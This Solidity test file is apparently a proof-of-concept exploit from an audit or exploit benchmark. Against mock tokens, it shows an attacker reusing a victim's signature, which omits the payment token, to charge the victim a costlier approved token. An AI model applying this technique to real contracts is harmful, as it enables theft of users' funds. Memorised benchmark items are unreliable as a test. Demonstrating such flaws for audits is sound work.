// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L08_r1 is ExhibitHarness {
    MockERC20 internal highToken;
    address internal victim;
    address internal attacker;
    address internal feeWallet;
    bytes32 internal pid;
    string internal proposal;
    string internal serverURL;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xCAFE);
        feeWallet = blueprint.feeCollectionWalletAddress();
        highToken = new MockERC20();
        pid = keccak256("victim-project");
        proposal = "proposal";
        serverURL = "app.crestal.network";

        _setupProtocol();
        _setupVictim();

        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);
        _measureToken(address(highToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        uint256 beforeBal = highToken.balanceOf(victim);
        bytes memory sig = _sign();

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(highToken), sig
        );

        uint256 afterBal = highToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000, "victim did not lose high cost");
        assertEq(highToken.balanceOf(feeWallet), 1000, "fee wallet did not receive");
    }

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(highToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.setCreateAgentTokenCost(address(highToken), 1000);
    }

    function _setupVictim() internal {
        mockToken.mint(victim, 10000);
        highToken.mint(victim, 10000);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        highToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _sign() internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
